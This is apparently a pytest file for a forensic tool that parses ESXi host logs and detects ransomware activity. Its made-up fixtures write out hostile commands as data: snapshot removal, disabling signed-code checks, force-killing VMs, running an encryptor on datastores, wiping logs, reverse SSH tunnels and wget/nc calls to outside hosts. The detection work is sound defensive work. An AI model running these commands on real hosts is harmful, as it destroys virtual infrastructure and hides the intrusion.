"""v3.0 item 2: ESXi host logs. All lines are made up in the forms Broadcom and published investigations show; addresses are documentation space."""

import gzip
import io
import tarfile
import time

import pytest
from fastapi.testclient import TestClient
from typer.testing import CliRunner

from afa.case_tools import case_find_indicator
from afa.cli import app
from afa.correlate import open_case
from afa.esxi import _safe, load, signs
from afa.gui import create_app
from afa.providers import CaseOfflinePlanner
from afa.report import render_case_html

CASE = "examples/sample-case"
DB = "192.0.2.12"                                   # DB-02 in the sample case, compromised at 09:30


def at(t):
    return f"2026-05-02T{t}Z" if t.count(":") == 2 else f"2026-05-02T{t}:00.123Z"


def ssh(t, ip=DB, user="root"):
    return f"{at(t)} In(38) sshd[1053654]: Accepted keyboard-interactive/pam for {user} from {ip} port 58470 ssh2"


def typed(t, cmd, user="root"):
    return f"{at(t)} In(14) shell[1053659]: [{user}]: {cmd}"


def hostd(t, msg, old=False):
    head = "info hostd[2099542] [Originator@6876 sub=Vimsvc.ha-eventmgr opID=5b1 user=root]" if old else "In(166) Hostd[2099542]: [Originator@6876 sub=Vimsvc.ha-eventmgr opID=5b1]"
    return f"{at(t)} {head} {msg}"


ATTACK = [typed("10:01", "vim-cmd vmsvc/getallvms"), typed("10:02", "for i in $(vim-cmd vmsvc/getallvms | awk '{print $1}'); do vim-cmd vmsvc/snapshot.removeall $i; done"),
          typed("10:03", "esxcli system settings advanced set -o /User/execInstalledOnly -i 0"), typed("10:04", "esxcli --formatter=csv vm process list | xargs -n1 esxcli vm process kill --type=force --world-id"),
          typed("10:05", "chmod +x /vmfs/volumes/datastore1/enc.out"), typed("10:06", "/vmfs/volumes/datastore1/enc.out /vmfs/volumes")]


def host(tmp_path, name="esx-01", **logs):
    d = tmp_path / "esxi" / name
    d.mkdir(parents=True, exist_ok=True)
    for log, lines in logs.items():
        (d / f"{log}.log").write_text("\n".join(lines) + "\n")
    return d


def one(tmp_path, **logs):
    return load(host(tmp_path, **logs))[0]


class TestLines:
    @pytest.mark.parametrize("log, line, user, ip", [
        ("auth", ssh("10:00"), "root", DB), ("auth", ssh("10:00").replace(" In(38)", ""), "root", DB), ("hostd", hostd("10:00", f"Accepted password for user root from {DB} - session=52f0e556"), "root", DB),
        ("hostd", hostd("10:00", f"Accepted password for user root from {DB}", old=True), "root", DB), ("auth", f"May  2 10:00:01 192.0.2.60 {at('10:00')} esx-01 sshd[7]: Accepted publickey for root from {DB} port 1 ssh2", "root", DB),
        ("auth", f"2026-05-02T10:00:02Z relay {at('10:00')} In(38) sshd[7]: Accepted publickey for root from ::ffff:{DB} port 1 ssh2", "root", DB)])
    def test_logins(self, tmp_path, log, line, user, ip):
        r = one(tmp_path, **{log: [line]})
        assert [(x["user"], x["ip"], x["first"][:16]) for x in r["logins"]] == [(user, ip, "2026-05-02T10:00")] and r["logins"][0]["source"].endswith("line 1")

    @pytest.mark.parametrize("log, line", [
        ("auth", f"{at('10:00')} In(38) sshd[1]: Failed password for root from {DB} port 5 ssh2"), ("auth", f"{at('10:00')} Er(35) sshd[1]: error: PAM: Authentication failure for root from {DB}"),
        ("auth", f"{at('10:00')} In(38) sshd[1]: Failed password for invalid user x from 203.0.113.9 port 1 ssh2 from {DB} port 5 ssh2"), ("hostd", hostd("10:00", f"Rejected password for user root from {DB}"))])
    def test_rejected_logins(self, tmp_path, log, line):
        r = one(tmp_path, **{log: [line] * 3})
        assert not r["logins"] and [(x["ip"], x["count"]) for x in r["rejected"]] == [(DB, 3)]

    def test_a_command_sent_with_the_login(self, tmp_path):
        r = one(tmp_path, auth=[f"{at('10:00')} In(38) sshd[1]: User 'root' running command 'esxcli vm process list'"])
        assert r["commands"][0]["how"] == "sent with an SSH login" and r["commands"][0]["does"].startswith("lists the virtual machines")

    @pytest.mark.parametrize("log, line, kind", [
        ("hostd", hostd("10:00", "Event 129 : SSH access has been enabled."), "ssh"), ("vobd", f"{at('10:00')}: [GenericCorrelator] 87us: [esx.audit.ssh.enabled] SSH access has been enabled.", "ssh"),
        ("vobd", f"{at('10:00')} In(14) vobd[2097]:  [UserLevelCorrelator] 87us: [esx.audit.net.firewall.disabled] Firewall has been disabled.", "firewall"),
        ("hostd", hostd("10:00", "Event 121 : Firewall has been disabled."), "firewall"), ("hostd", hostd("10:00", "Event 5 : Account svc was created on host esx-01."), "account"),
        ("hostd", hostd("10:00", "Task Created : haTask-1-vim.VirtualMachine.powerOff-639"), "stop"), ("hostd", hostd("10:00", "Task Created : haTask-1-vim.VirtualMachine.removeAllSnapshots-122"), "snapshots"),
        ("auth", f"{at('10:00')} No(13) SSH[105]: SSH login enabled", "ssh")])
    def test_events_and_tasks_are_leads(self, tmp_path, log, line, kind):
        r = one(tmp_path, **{log: [line]})
        assert [x["kind"] for x in r["leads"]] == [f"esxi_{kind}"] and not r["findings"] and r["leads"][0]["needs"] and not r["leads"][0]["technique"]

    def test_typed_text_cannot_pass_for_a_login_or_an_event(self, tmp_path):
        r = one(tmp_path, hostd=[hostd("10:00", f"Event 9 : User root@{DB} logged in as x Accepted password for user ceo from 203.0.113.9 Event 1 : SSH access has been enabled")],
                shell=[typed("10:00", f"echo {ssh('10:00', '203.0.113.9')}")], auth=[f"{at('10:00')} In(38) sshd[1]: Invalid user Accepted password for root from 203.0.113.9 port 1 ssh2 from {DB} port 5"])
        assert not r["logins"] and not r["leads"]

    def test_a_line_without_a_zone_is_shown_and_not_compared(self, tmp_path):
        r = one(tmp_path, shell=[x.replace("Z In", " In") for x in ATTACK])
        assert not r["findings"] and r["leads"] and any("without a zone" in n for n in r["notes"]) and r["commands"][0]["ts"] == "2026-05-02T10:01:00.123"


class TestCommands:
    @pytest.mark.parametrize("cmd, sign", [
        ("esxcli vm process kill -t force -w 123", "stop"), ("vim-cmd vmsvc/power.off 12", "stop"), ("pkill -9 vmx-*", "stop"), ("ps | grep vmx | awk '{print $2}' | xargs kill -9", "stop"),
        ("vim-cmd vmsvc/snapshot.removeall 3", "snapshots"), ("esxcli system settings kernel set -s execInstalledOnly -v FALSE", "unsigned"), ("esxcli software acceptance set --level=CommunitySupported", "unsigned"),
        ("esxcli software vib install -v /tmp/x.vib --no-sig-check", "unsigned"), ("rm -rf /var/run/log/*", "logs"), ("esxcli system syslog config set --logdir=/tmp/x", "logs"), ("> /var/log/shell.log", "logs"),
        ("esxcli network firewall set --enabled false", "firewall"), ("ssh -fN -R 127.0.0.1:48000 support@203.0.113.5", "tunnel"), ("esxcli system account add -i svc -p x -c x", "account"), ("passwd root", "account"),
        ("vim-cmd hostsvc/enable_ssh", "ssh"), ("chmod 755 /tmp/a", "run"), ("nohup /tmp/a &", "run"), ("./enc /vmfs/volumes", "run"), ("wget http://203.0.113.5/a", "fetch"), ("esxcli vm process list", "look")])
    def test_each_sign(self, cmd, sign):
        assert sign in dict(signs(cmd))

    @pytest.mark.parametrize("cmd", ["ls -la /tmp", "cat /etc/passwd", "vi /etc/vmware/config", "chmod 644 /tmp/a", "esxcli network ip interface list", "ssh admin@203.0.113.5", "tail -f /var/log/vmkernel.log", "cd /vmfs/volumes/datastore1",
                                     "esxcli system settings kernel list -o execInstalledOnly", "esxcli software vib list", "esxtop", "esxcli system syslog config get"])
    def test_ordinary_commands_have_none(self, cmd):
        assert not signs(cmd)

    @pytest.mark.parametrize("cmd", ["esxcli system account add -i svc -p S3cret! -c S3cret!", "esxcli system account set --password='S3cret! x' --password-confirmation 'S3cret! x' -i root", "echo 'S3cret!' | passwd --stdin root",
                                     "echo -e \"S3cret!\\nS3cret!\" | passwd root", "wget ftp://me:S3cret!@203.0.113.5/a", "curl --token=S3cret! x", "openssl passwd S3cret!"])
    def test_no_password_is_shown(self, cmd, tmp_path):
        h = one(tmp_path, shell=[typed("10:00", cmd)])
        assert any("S3cret" in text for _, text, _, _ in h.pop("records"))             # it is searched whole
        assert "S3cret" not in _safe(cmd) and "S3cret" not in str(h)
        case = open_case([], esxi=[one(tmp_path / "b", shell=[typed("10:00", cmd)])])     # and shown masked wherever it is found
        found = case_find_indicator(case, "S3cret")
        assert found["items"] and "S3cret" not in str(found["items"]) + str(found["by_host"]) and "S3cret" not in str(case.campaign)


class TestWhatItAddsUpTo:
    def test_servers_stopped_and_a_foreign_program_is_a_finding(self, tmp_path):
        r = one(tmp_path, shell=ATTACK)
        assert [x["technique"] for x in r["findings"]] == ["T1489", "T1490"]
        f = r["findings"][0]
        assert "snapshots were removed, and the check for signed programs was switched off" in f["statement"] and all("shell.log line" in x for x in f["evidence"]) and "encrypted shows only on the datastore" in f["caveat"]
        assert not r["leads"]

    def test_a_patch_night_is_not(self, tmp_path):
        night = [typed(f"22:0{i}", f"vim-cmd vmsvc/power.shutdown {i}") for i in range(9)] + [typed("22:10", "vim-cmd vmsvc/snapshot.removeall 4"), typed("22:12", "esxcli software vib update -d /vmfs/volumes/ds/patch.zip")]
        r = one(tmp_path, shell=night)
        assert not r["findings"] and [x["kind"] for x in r["leads"]] == ["esxi_shutdown", "esxi_snapshots"] and r["leads"][0]["needs"]

    def test_one_server_stopped_or_hours_between_is_not(self, tmp_path):
        assert not one(tmp_path / "a", shell=[typed("10:00", "vim-cmd vmsvc/power.off 4"), typed("10:01", "/tmp/tool")])["findings"]
        assert not one(tmp_path / "b", shell=[typed("10:00", "pkill vmx-*"), typed("12:01", "/tmp/tool")])["findings"]
        three = [typed(f"10:0{i}", f"vim-cmd vmsvc/power.off {i}") for i in range(3)]
        tasks = [hostd(f"10:0{i}", f"Task Created : haTask-{i}-vim.VirtualMachine.powerOff-63{i}") for i in range(3)]
        assert not one(tmp_path / "c", shell=three + [typed("10:04", "/tmp/tool")], hostd=tasks)["findings"]

    def test_quiet_logs_say_what_was_and_was_not_given(self, tmp_path):
        r = one(tmp_path, shell=[typed("10:00", "ls")])
        assert not r["findings"] + r["leads"] and any("auth.log, hostd.log was not given" in n for n in r["notes"]) and r["reach"]["shell"][0].startswith("2026-05-02T10:00")
        (tmp_path / "none").mkdir()
        assert "not a clean result" in load(tmp_path / "none")[0]["notes"][0]


class TestFiles:
    def test_folders_bundles_and_rotated_logs(self, tmp_path):
        d = host(tmp_path, shell=[typed("10:00", "ls")])
        (d / "shell.0.gz").write_bytes(gzip.compress((typed("09:00", "ls") + "\n" + typed("10:00", "ls") + "\n").encode()))
        with tarfile.open(tmp_path / "esxi" / "esx-02.tgz", "w:gz") as t:
            for name, data in (("esx-02/var/run/log/auth.log", (ssh("10:00") + "\n").encode()), ("esx-02/var/run/log/hostd.1.gz", gzip.compress(hostd("08:00", "Event 1 : SSH access has been enabled.").encode())), ("../../etc/x", b"x")):
                i = tarfile.TarInfo(name)
                i.size = len(data)
                t.addfile(i, io.BytesIO(data))
        a, b = load(tmp_path / "esxi")
        assert (a["host"], a["command_count"], b["host"], len(b["logins"]), len(b["leads"])) == ("esx-01", 2, "esx-02", 1, 1)
        assert any("in more than one file" in n for n in a["notes"]) and all(len(f["sha256"]) == 64 for f in a["files"] + b["files"])

    def test_damaged_files_cost_only_themselves(self, tmp_path):
        d = host(tmp_path, shell=ATTACK)
        (d / "auth.0.gz").write_bytes(gzip.compress(ssh("10:00").encode())[:30])
        (tmp_path / "esxi" / "broken.tgz").write_bytes(b"not a bundle")
        broken, good = load(tmp_path / "esxi")
        assert good["findings"] and any("could not be read to its end" in n for n in good["notes"]) and any("could not be read" in n for n in broken["notes"])

    @pytest.mark.parametrize("log, text", [("shell", "[root]: " + "vmx " * 15000), ("shell", "[root]: " + "ssh -" * 12000), ("shell", "[root]: " + "echo " * 12000 + "passwd"), ("shell", "[root]: " + "-p " * 20000),
                                           ("shell", "[root]: " + "esxcli vm process " * 3500), ("shell", "[root]: " + "chmod " * 10000), ("hostd", "[Originator@" + "a" * 60000), ("auth", "Failed password for " + " from 1" * 9000),
                                           *[("shell", "[root]: " + x * (60000 // len(x))) for x in ("curl ", "curl -u", "grep ", "vmx |", "set execInstalledOnly ", "rm ", "cp /a ", "ssh ", "getallvms ", "sed -i ", "echo x|", "-p a ", "kill ", "for a in ", "a@b.")]])
    def test_no_line_can_stall_it(self, tmp_path, log, text):
        proc = {"shell": "shell", "hostd": "hostd", "auth": "sshd"}[log]
        d, start = host(tmp_path, **{log: [f"{at('10:00')} {proc}[1]: {text}"] * 5}), time.process_time()
        load(d)
        assert time.process_time() - start < 2


class TestInACase:
    def logs(self, tmp_path):
        return load(host(tmp_path, auth=[ssh("08:00"), ssh("10:00"), ssh("10:00", "192.0.2.99")], shell=ATTACK))

    def test_a_login_from_a_compromised_host_is_named_and_is_no_pivot(self, tmp_path):
        c = open_case(CASE, esxi=self.logs(tmp_path))
        x = c.campaign["esxi"]["hosts"][0]["logins"][0]
        assert x["from"][0].startswith("DB-02, compromised from 2026-05-02T09:30:00") and "1 of these 2 came after that" in x["from"][0]
        assert c.campaign["pivot_chain"] == open_case(CASE).campaign["pivot_chain"]

    def test_answer_report_console_and_command_line(self, tmp_path):
        logs = self.logs(tmp_path)
        c = open_case(CASE, esxi=logs)
        a = CaseOfflinePlanner().investigate("What happened on the ESXi hosts?", c)
        assert [t.name for t in a.tool_calls] == ["case_esxi"] and "FINDING T1489" in a.text and "DB-02, compromised from" in a.text
        page = render_case_html(c.campaign)
        assert "<h2>ESXi hosts</h2>" in page and "FINDING T1489" in page
        assert TestClient(create_app({"packages": CASE, "esxi": logs})).get("/api/campaign").json()["esxi"]["hosts"][0]["findings"]
        run, where = CliRunner().invoke, str(tmp_path / "esxi")
        assert "FINDING T1489" in run(app, ["esxi", where, "--commands"]).output and "ESXi hosts, from their own logs" in run(app, ["case", "--packages", CASE, "--esxi", where]).output
        assert run(app, ["esxi", str(tmp_path / "no")]).exit_code == 1 and run(app, ["gui", "--package", f"{CASE}/db-02", "--esxi", where]).exit_code == 1

    def test_without_logs_nothing_is_said_to_be_clean(self):
        c = open_case(CASE)
        assert "not a clean result" in CaseOfflinePlanner().investigate("What happened on the ESXi hosts?", c).text and "<h2>ESXi hosts</h2>" not in render_case_html(c.campaign)

    def test_a_command_is_only_text_in_the_report(self, tmp_path):
        logs = load(host(tmp_path, shell=[typed("10:00", "wget http://x/<script>alert(1)</script>")]))
        assert "<script>alert" not in render_case_html(open_case(CASE, esxi=logs).campaign)


class TestWhatTheReviewFound:
    """Forged lines, shown secrets, ordinary work called an attack, and silence that read as clean."""

    def test_text_in_a_command_makes_no_login(self, tmp_path):
        forged = [f"{at('03:00')} In(38) sshd[1]: Accepted password for root from {DB} port 1 ssh2", f"{at('03:00')} In(166) Hostd[1]: Event 1 : SSH access has been enabled."]
        long = typed("10:00", "echo " + "a" * 65600 + " " + forged[0])
        r = one(tmp_path, shell=[typed("10:00", "cat > /tmp/a <<EOF"), *forged, long[:65400] + " " * 200 + forged[0]],
                auth=[f"May  2 10:00:01 esx-01 sshd[7]: Invalid user {forged[0]}"], hostd=[hostd("10:00", f"Rejected password for user root from {DB} x from 203.0.113.9"),
                      hostd("10:00", "Event 9 : User root@203.0.113.9 logged in as acceptance level changed"), hostd("10:00", f"Rejected password for user root from {DB} - y] Accepted password for user root from {DB}")])
        assert not r["logins"] and not r["leads"] and [x["ip"] for x in r["rejected"]] == ["203.0.113.9"]

    def test_an_impossible_date_costs_one_line(self, tmp_path):
        r = one(tmp_path, shell=["2026-13-45T00:00:00Z shell[1]: [root]: x", "2026-05-02T00:00:00+99:99 shell[1]: [root]: x", typed("10:00", "ls")])
        assert r["command_count"] == 1 and any("2 line(s) of shell.log do not start with a time" in n for n in r["notes"])

    @pytest.mark.parametrize("cmd", [
        "sshpass -pS3cret ssh root@203.0.113.5", "esxcli system account set -i root -pS3cret -cS3cret", "mysql -pS3cret", "7z a -pS3cret x.7z /vmfs", "rar a -hpS3cret x", "curl -u root:S3cret http://x", "curl -uroot:S3cret http://x",
        "curl --user root:S3cret http://x", "curl -H 'Authorization: Bearer S3cret' x", "curl -d '{\"password\":\"S3cret\"}' x", "passwd root <<< S3cret", "chpasswd <<< root:S3cret", "cat <<<S3cret | passwd", "SSHPASS=S3cret sshpass -e ssh x",
        "DB_PASSWORD=S3cret x", "ESX_PASS=S3cret x", "x --psk S3cret", "x -psk=S3cret", "x --pass-phrase S3cret", "x --access-token S3cret", "esxcli network ip ipsec sa add --encryption-key S3cret", "x --integrity-key=S3cret",
        "wget --http-password S3cret http://x", "esxcli system snmp set --communities S3cret", "openssl enc -aes256 -k S3cret", "openssl enc -K S3cret", "smbclient //x/y -U a%S3cret", "wget ftp://me:p@S3cret@203.0.113.5/a",
        'esxcli system account add -i a -p "a\\"S3cret"', "esxcli system account add -i a -p 'a b S3cret'", "echo root:a\\;S3cret | chpasswd", "passwd root S3cret", "/tmp/enc -pS3cret /vmfs/volumes", "/tmp/enc -p S3cret", "x -p $(echo S3cret)"])
    def test_no_secret_is_shown_however_it_is_typed(self, cmd):
        assert "S3cret" not in _safe(cmd), _safe(cmd)

    @pytest.mark.parametrize("cmd", ["sh -c 'pkill -9 vmx-*'", "mkdir -p /tmp/evil", "nc -p 4444 203.0.113.5", ATTACK[1].split("]: ")[2], ATTACK[2].split("]: ")[2]])
    def test_what_holds_no_secret_is_shown_whole(self, cmd):
        assert _safe(cmd) == cmd
    def test_a_command_with_a_secret_still_says_what_it_did(self):
        assert _safe("esxcli system account add -i svc -p x9! -c x9! --description=d") == "esxcli system account add -i [not shown] -p [not shown] -c [not shown] --description[not shown]"
        assert _safe("sshpass -p x9! ssh root@203.0.113.5 /tmp/a") == "sshpass -p [not shown] ssh [not shown]@203.0.113.5 /tmp/a"

    def test_the_published_ransomware_sequence_is_a_finding(self, tmp_path):
        r = one(tmp_path, shell=[typed("10:00", "chmod +x /tmp/enc"), typed("10:01", "/tmp/enc --path /vmfs/volumes"),
                                 typed("10:00", "esxcli --formatter=csv --format-param=fields==\"WorldID,DisplayName\" vm process list | awk -F ',' '{system(\"esxcli vm process kill --type=force --world-id=\" $1)}'")])
        assert [f["technique"] for f in r["findings"]] == ["T1489"] and "stopped by force" in r["findings"][0]["statement"]

    @pytest.mark.parametrize("cmd, sign", [
        ("esxcfg-advcfg -s 0 /User/execInstalledOnly", "unsigned"), ("localcli vm process kill -t force -w 1", "stop"), ("vim-cmd vmsvc/destroy 3", "destroy"), ("vim-cmd vmsvc/power.suspend 3", "stop"), ("rm -rf /vmfs/volumes/ds/vm1", "destroy"),
        ("vmkfstools -U /vmfs/volumes/ds/a.vmdk", "destroy"), ("vim-cmd hostsvc/autostartmanager/enable_autostart 0", "autostart"), ("esxcli network firewall set -e false", "firewall"), ("esxcli network firewall ruleset set -r sshClient -e true", "firewall"),
        ("cd /var/log; rm -f *.log", "logs"), ("find /var/log -delete", "logs"), ("unset HISTFILE", "logs"), ("/etc/init.d/syslog stop", "logs"), ("echo x >> /var/spool/cron/crontabs/root", "persist"), ("setsid /tmp/x", "run"), ("timeout 9 /tmp/x", "run"),
        ("python3.5 /tmp/a.py", "run"), ("esxcli software vib install -v /tmp/x.vib", "package"), ("echo k >> /etc/ssh/keys-root/authorized_keys", "account")])
    def test_more_documented_steps(self, cmd, sign):
        assert sign in dict(signs(cmd))

    def test_reading_the_login_keys_changes_nothing(self):
        assert not signs("cat /etc/ssh/keys-root/authorized_keys")

    @pytest.mark.parametrize("lines", [
        [typed("22:00", "sh /vmfs/volumes/datastore1/scripts/ups.sh"), typed("22:01", "for i in $(vim-cmd vmsvc/getallvms); do vim-cmd vmsvc/power.shutdown $i; done")],
        [typed("22:00", "chmod +x /tmp/updater; /tmp/updater"), typed("22:01", "for i in $(vim-cmd vmsvc/getallvms); do vim-cmd vmsvc/power.off $i; done"), typed("22:02", "vim-cmd vmsvc/snapshot.removeall 7")]])
    def test_a_maintenance_script_is_a_lead(self, tmp_path, lines):
        r = one(tmp_path, shell=lines, hostd=[hostd("21:30", "Task Created : haTask-12-vim.vm.Snapshot.remove-44")])
        assert not r["findings"] and len(r["leads"]) >= 3 and any("on virtual machine 12 [" in e for x in r["leads"] for e in x["evidence"])

    def test_the_edges_of_the_rule(self, tmp_path):
        def found(name, n, minute, ran="/tmp/tool"):
            stops = [typed("10:00", f"esxcli vm process kill -t force -w {i}") for i in range(n)]
            return bool(one(tmp_path / name, shell=stops + [typed(minute, ran)])["findings"])
        assert found("a", 5, "11:00") and not found("b", 4, "11:00") and not found("c", 5, "11:01") and not found("d", 5, "11:00", "ls")
        r = one(tmp_path / "e", shell=ATTACK + [typed("10:08", "esxcli network firewall set -e false")])
        assert r["findings"] and [x["kind"] for x in r["leads"]] == ["esxi_firewall"]

    @pytest.mark.parametrize("line", [f"2026-05-02T10:00:00.123456+00:00 esx-07 sshd[1]: Accepted publickey for root from {DB} port 1 ssh2", f"<38>1 2026-05-02T10:00:00.123Z esx-07 sshd 1 - - Accepted publickey for root from {DB} port 1 ssh2",
                                      f"<38>May  2 10:00:01 esx-07 sshd[7]: Accepted publickey for root from {DB} port 1 ssh2"])
    def test_relayed_forms(self, tmp_path, line):
        r = one(tmp_path, auth=[line])
        assert r["logins"][0]["ip"] == DB and r["names"] == ["esx-07"]
        assert (r["logins"][0]["undated"] == 1) == ("May" in line)

    def test_more_logins(self, tmp_path):
        r = one(tmp_path, vobd=[f"{at('10:00')}: [GenericCorrelator] 1us: [esx.audit.ssh.session.opened] SSH session was opened for 'root@{DB}'."], auth=[f"{at('10:00')} sshd[1]: Accepted publickey for root from fe80::1%vmk0 port 1 ssh2"],
                hostd=[f"{at('10:00')} esx-07 Hostd: info hostd[2099] [Originator@6876 sub=Default] Accepted password for user root from {DB}"])
        assert {(x["how"].split(",")[0], x["ip"]) for x in r["logins"]} == {("SSH", DB), ("SSH (publickey)", "fe80::1"), ("host client or API", DB)}

    def test_what_was_not_read_is_said(self, tmp_path):
        d = host(tmp_path, auth=[ssh("10:00")])
        for name in ("etc/init.d/hostd", "etc/pam.d/system-auth", "bin/shell"):
            (d / name).parent.mkdir(parents=True, exist_ok=True)
            (d / name).write_text("x")
        (d / "shell.log").write_text("")
        (d / "hostd.log").write_text("garbage\n")
        (d / "more.zip").write_bytes(b"x")
        (tmp_path / "other").write_text(ssh("10:00", "203.0.113.200"))
        (d / "auth.1.log").symlink_to(tmp_path / "other")
        r = load(d)[0]
        said = " ".join(r["notes"])
        for text in ("shell.log is empty", "shell.log was not given", "No line of hostd.log could be read", "more.zip is an archive and was not read", "auth.1.log is a link to somewhere else"):
            assert text in said, text
        assert len(r["logins"]) == 1 and len(r["files"]) == 3

    def test_how_a_host_is_named(self, tmp_path):
        d = host(tmp_path, "esx-esx01-2026")
        (d / "var/run/log").mkdir(parents=True)
        (d / "etc").mkdir()
        for n, line in (("auth", ssh("10:00")), ("shell", typed("10:00", "ls"))):
            (d / f"var/run/log/{n}.log").write_text(line)
        deep = d / "var/run/log"
        for given in (d, d / "var", deep, [deep / "auth.log", deep / "shell.log"], d.parent):
            got = load(given)
            assert [(h["host"], len(h["logins"]), h["command_count"]) for h in got] == [("esx-esx01-2026", 1, 1)], given
        assert [h["host"] for h in load([d, deep])] == ["esx-esx01-2026", "esx-esx01-2026 (2)"]

    def test_all_rejected_sources_are_counted(self, tmp_path):
        from afa.esxi import lines
        r = one(tmp_path, auth=[f"{at('10:00')} sshd[1]: Failed password for root from 203.0.113.{i} port 5 ssh2" for i in range(9)])
        assert "4 more source(s) of rejected logins" in lines(r)

    def test_a_login_minutes_after_the_compromise_is_not_ordered(self, tmp_path):
        x = open_case(CASE, esxi=load(host(tmp_path, auth=[ssh("09:32")]))).campaign["esxi"]["hosts"][0]["logins"][0]
        assert "which came first is not established" in x["from"][0] and not x["after_compromise"]

    def test_a_login_from_a_vpn_address(self, tmp_path):
        from test_vpn import IN, asa_session, read
        vpn = read(tmp_path, asa_session("2026-05-02T09:59:00Z", "2026-05-02T11:00:00Z"))
        logins = open_case(CASE, vpn=vpn, esxi=load(host(tmp_path, auth=[ssh("10:00", IN), ssh("11:02", IN, "late")]))).campaign["esxi"]["hosts"][0]["logins"]
        assert "the VPN session of jdoe" in logins[0]["from"][0] and not logins[1]["from"]

    @pytest.mark.parametrize("q, there", [("How did the attacker move between the VMs?", False), ("What is the root cause on the VMs?", False), ("Were snapshots removed?", True), ("Which VMs were stopped?", True), ("What happened on the hypervisor?", True)])
    def test_routing(self, tmp_path, q, there):
        c = open_case(CASE, esxi=load(host(tmp_path, shell=ATTACK)))
        assert ("case_esxi" in [t.name for t in CaseOfflinePlanner().investigate(q, c).tool_calls]) == there

    def test_many_commands_keep_the_telling_ones(self, tmp_path):
        r = one(tmp_path, shell=[typed("09:00", "ls")] * 600 + ATTACK)
        assert r["command_count"] == 606 and len(r["commands"]) == 500 and sum(bool(c["does"]) for c in r["commands"]) == 6


class TestTheSecondReview:
    BEFORE = [typed("10:00", "chmod +x /tmp/updater"), typed("10:01", "for i in $(vim-cmd vmsvc/getallvms); do vim-cmd vmsvc/power.off $i; done")]

    @pytest.mark.parametrize("lines", [
        BEFORE + [typed("10:02", "esxcli software vib list | awk -F ' ' '{print $1}'")], BEFORE + [typed("10:02", "esxcli software vib list; tail -f /var/log/esxupdate.log")],
        BEFORE + [typed("10:02", "rm /tmp/patch.zip; tail /var/log/hostd.log")], BEFORE + [typed("10:02", "esxcli system syslog config set --loghost=tcp://192.0.2.9:514")],
        [typed("10:00", "./tool.sh"), typed("10:01", "esxcli vm process list | grep -A3 web01; esxcli vm process kill -t force -w 123")],
        [typed("10:00", "./tool.sh"), typed("10:01", "esxcli vm process list | grep web01 | awk '{print $1}' | xargs esxcli vm process kill -t force -w")],
        [typed("10:00", "./tool.sh")] + [typed(f"10:0{i}", "esxcli vm process kill -t force -w 123") for i in range(1, 8)],
        [typed("10:00", "./tool.sh")] + [typed(f"10:0{i}", f"esxcli vm process kill --type=soft -w {i}") for i in range(1, 8)],
        [typed(t, f"esxcli vm process kill -t force -w {i}") for i, t in enumerate(("09:05", "09:10", "10:00", "10:50", "10:55"))] + [typed("10:58", "./tool.sh")]])
    def test_these_are_no_finding(self, tmp_path, lines):
        assert not one(tmp_path, shell=lines)["findings"]

    def test_the_start_of_the_program_is_never_lost(self, tmp_path):
        r = one(tmp_path, shell=[typed("10:00", "pkill -9 vmx-*")] + [typed(f"10:0{i}", f"chmod +x /tmp/ok{i}") for i in range(1, 9)] + [typed("10:09", "/tmp/ENCRYPTOR /vmfs/volumes")])
        assert any("ENCRYPTOR" in e for e in r["findings"][0]["evidence"]) and any("4 record(s)" in x["statement"] for x in r["leads"])

    @pytest.mark.parametrize("proc", ["sshd-session", "sshd-auth"])
    def test_newer_openssh_names(self, tmp_path, proc):
        assert one(tmp_path, auth=[ssh("10:00").replace("sshd", proc)])["logins"]

    def test_a_log_from_an_unknown_program_is_not_quiet(self, tmp_path):
        assert any("No line of auth.log is from the program that writes this log" in n for n in one(tmp_path, auth=[ssh("10:00").replace("sshd", "dropbear")])["notes"])

    @pytest.mark.parametrize("cmd", ["esxcli -s 203.0.113.5 -u root -p 9S3cret vm process list", "/tmp/enc -p 9S3cret /vmfs", "x -p9S3cret", "curl -ku root:S3cret https://x", "curl -sSu root:S3cret https://x",
                                     "esxcli iscsi adapter auth chap set -A vmhba64 -N n -S S3cret", "/usr/lib/vmware/likewise/bin/domainjoin-cli join corp.example admin S3cret", "ldapsearch -w S3cret", "x --pw S3cret", "export PW=S3cret",
                                     "curl -b 'session=S3cret' x", "wget 'https://x.example/a?se=1&sig=S3cret'", "vim-cmd vimsvc/license --set=S3cret", "echo '/S3cret' | passwd --stdin root", "echo '$S3cret' | passwd --stdin root",
                                     "esxcli system account set -i root -p 'my /S3cret' -c 'my /S3cret'"])
    def test_more_secrets(self, cmd):
        assert "S3cret" not in _safe(cmd), _safe(cmd)
        assert "admin" not in _safe("echo admin | passwd --stdin root")

    def test_what_is_shown_and_what_is_cut(self):
        for cmd in ("find /vmfs/volumes -name '*.vmdk' -print", "cp -p evil.sh b"):
            assert _safe(cmd) == cmd
        assert "evil.example" in _safe("wget ftp://u:p@evil.example/a") and _safe("ls " + "a" * 900).endswith("[cut]")

    def test_padding_hides_nothing(self, tmp_path):
        r = one(tmp_path, shell=[typed("10:00", "echo " + "a" * 9000 + "; esxcli vm process kill -t force -w 1; /tmp/x"), typed("10:00", "b" * 70000)])
        assert {x["kind"] for x in r["leads"]} == {"esxi_stop", "esxi_run"} and any("Only their start was read" in n for n in r["notes"])

    @pytest.mark.parametrize("cmd", ["ssh -l root 192.0.2.5", "esxcli network firewall ruleset list | grep enabled", "ls 2>/dev/null; cat /var/spool/cron/crontabs/root", "cp /etc/rc.local.d/local.sh /tmp/bak",
                                     "cp /etc/ssh/keys-root/authorized_keys /vmfs/volumes/ds/", "cat x >/dev/null; ls /etc/ssh/keys-root/authorized_keys", "cat a.vmx | grep kill", "echo $HISTFILE",
                                     "esxcli system settings kernel set -s execInstalledOnly -v TRUE; echo 0"])
    def test_more_ordinary_commands(self, cmd):
        assert not signs(cmd)

    def test_hosts_are_never_merged(self, tmp_path):
        stop, run = [typed("10:00", "pkill -9 vmx-*")], [typed("10:01", "/tmp/x")]
        host(tmp_path, "esx-01", shell=stop)
        host(tmp_path, "esx-02", shell=run)
        (tmp_path / "esxi" / "auth.log").write_text(ssh("10:00"))
        assert [h["host"] for h in load(tmp_path / "esxi")] == ["esx-01", "esx-02", "esxi"]
        flat = tmp_path / "flat"
        flat.mkdir()
        (flat / "esx-01_shell.log").write_text(stop[0])
        (flat / "esx-02_shell.log").write_text(run[0])
        got = load(flat)
        assert [h["host"] for h in got] == ["esx-01", "esx-02"] and not any(h["findings"] for h in got)
        both = tmp_path / "server"
        both.mkdir()
        (both / "shell.log").write_text("\n".join(x.replace(" In(14)", f" In(14) esx-0{i}") for i, x in enumerate(stop + run, 1)))
        got = load(both)
